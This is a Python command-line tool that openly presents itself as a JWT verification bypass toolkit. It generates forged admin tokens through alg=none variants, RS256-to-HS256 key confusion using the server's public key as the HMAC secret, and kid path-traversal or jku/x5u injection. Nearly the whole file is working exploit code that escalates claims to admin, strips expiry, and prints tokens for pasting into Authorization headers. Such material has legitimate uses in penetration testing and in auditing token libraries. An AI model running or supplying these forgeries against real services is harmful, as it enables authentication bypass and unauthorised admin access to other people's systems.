#!/usr/bin/env python3
"""
jwt_none.py - JWT verification bypass toolkit.

Build: nothing (stdlib).
Use:   python jwt_none.py forge --token <jwt> --admin
       python jwt_none.py forge --claims '{"sub":"admin","role":"admin"}'
       python jwt_none.py confuse --token <jwt> --pubkey server_pub.pem --admin
       python jwt_none.py kid --token <jwt> --inject ../../../../dev/null

Three independent bugs, all still found in the wild:

1. alg=none.  Libraries that parse the header and then skip verification when
   `alg` is "none" (including the case variants "None", "NONE", "nOnE" that
   some string comparisons miss). Payload is whatever you want; signature is
   empty or absent.

2. RS256 -> HS256 key confusion.  The server verifies with a public key. If it
   does not pin the algorithm, we sign with HMAC-SHA256 using the *public key
   bytes* as the secret. The verifier, told alg=HS256, HMACs with the same
   bytes and the signatures agree.

3. kid / jku injection.  A `kid` that is spliced into a filesystem path
   (../../../../dev/null selects an empty key), or a `jku`/`x5u` that points at
   a JWKS you host.

Each variant is emitted as a full token so you can paste them all into the same
header in Burp and see which one the target honours.
"""

import argparse
import base64
import hashlib
import hmac
import json
import sys


def b64u(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_dec(s):
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def split(token):
    parts = token.split(".")
    if len(parts) < 2:
        raise SystemExit("not a JWT")
    header = json.loads(b64u_dec(parts[0]))
    payload = json.loads(b64u_dec(parts[1]))
    sig = parts[2] if len(parts) > 2 else ""
    return header, payload, sig


def match_padding(orig_sig):
    """Return the signature length implied by the original token (0/32/64)."""
    try:
        return len(b64u_dec(orig_sig))
    except Exception:
        return 32


def forge_none(header, payload):
    out = []
    variants = ["none", "None", "NONE", "nOnE", "nOne"]
    for alg in variants:
        h = dict(header)
        h["alg"] = alg
        h.pop("typ", None)
        tok = b64u(json.dumps(h, separators=(",", ":"))) + "." + \
              b64u(json.dumps(payload, separators=(",", ":")))
        out.append((alg + "/empty", tok + "."))
        out.append((alg + "/absent", tok))
        out.append((alg + "/dotted", tok + ".AAAA"))
    return out


def forge_hs(payload, secret, header=None):
    h = {"alg": "HS256", "typ": "JWT"}
    if header:
        h.update({k: v for k, v in header.items() if k not in ("alg",)})
    signing_input = b64u(json.dumps(h, separators=(",", ":"))) + "." + \
                    b64u(json.dumps(payload, separators=(",", ":")))
    sig = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64u(sig)


def pem_to_der(pem):
    """Public key bytes as the verifier sees them: try several extractions."""
    txt = pem.decode() if isinstance(pem, bytes) else pem
    body = "".join(line for line in txt.splitlines() if "-----" not in line)
    try:
        der = base64.b64decode(body)
    except Exception:
        der = body.encode()
    return der


def cmd_forge(args):
    if args.token:
        header, payload, orig_sig = split(args.token)
    else:
        header = {"alg": "RS256", "typ": "JWT"}
        payload = json.loads(args.claims) if args.claims else {"sub": "admin"}
        orig_sig = ""

    if args.admin:
        payload["role"] = "admin"
        payload.setdefault("admin", True)
        payload.setdefault("is_admin", True)
        payload.setdefault("scopes", ["admin", "write"])
        payload.pop("exp", None)

    print("# paste these into the Authorization header, one at a time\n")
    for name, tok in forge_none(header, payload):
        print(f"[{name}]")
        print(tok + "\n")

    if args.secret:
        print("[HS256/known-secret]")
        print(forge_hs(payload, args.secret.encode(), header) + "\n")
    return 0


def cmd_confuse(args):
    header, payload, _ = split(args.token)
    if args.admin:
        payload["role"] = "admin"
        payload["admin"] = True
        payload.pop("exp", None)
    with open(args.pubkey, "rb") as f:
        pub = f.read()

    candidates = {
        "pem-as-is": pub,
        "pem-no-trailer": pub.replace(b"-----END PUBLIC KEY-----", b"").strip(),
        "der-bytes": pem_to_der(pub),
        "pub-key-line": b"".join(l for l in pub.splitlines() if b"-----" not in l),
    }
    print("# RS256->HS256 key confusion: HMAC secret = public key material\n")
    for name, secret in candidates.items():
        if not secret:
            continue
        tok = forge_hs(payload, secret, header)
        print(f"[{name}] secret_len={len(secret)}")
        print(tok + "\n")
    return 0


def cmd_kid(args):
    header, payload, _ = split(args.token)
    if args.admin:
        payload["role"] = "admin"
        payload["admin"] = True
        payload.pop("exp", None)
    header = dict(header)
    header["kid"] = args.inject
    if args.jku:
        header["jku"] = args.jku
        header["x5u"] = args.jku.replace("jwks.json", "cert.pem")
    body = b64u(json.dumps(header, separators=(",", ":"))) + "." + \
           b64u(json.dumps(payload, separators=(",", ":")))
    print(f"[kid={args.inject}]")
    print(body + "." + ("A" * 43) + "\n")
    print("# if kid is spliced into a path, ../../../../dev/null gives an empty key,")
    print("# and an empty key verifies an empty HMAC - try signing with b'' next.")
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description="JWT verification bypass toolkit")
    sub = ap.add_subparsers(dest="cmd", required=True)

    f = sub.add_parser("forge")
    f.add_argument("--token")
    f.add_argument("--claims")
    f.add_argument("--secret", help="known HMAC secret")
    f.add_argument("--admin", action="store_true")

    c = sub.add_parser("confuse")
    c.add_argument("--token", required=True)
    c.add_argument("--pubkey", required=True, help="server public key PEM")
    c.add_argument("--admin", action="store_true")

    k = sub.add_parser("kid")
    k.add_argument("--token", required=True)
    k.add_argument("--inject", required=True)
    k.add_argument("--jku")
    k.add_argument("--admin", action="store_true")

    args = ap.parse_args(argv)
    if args.cmd == "forge":
        return cmd_forge(args)
    if args.cmd == "confuse":
        return cmd_confuse(args)
    return cmd_kid(args)


if __name__ == "__main__":
    sys.exit(main())
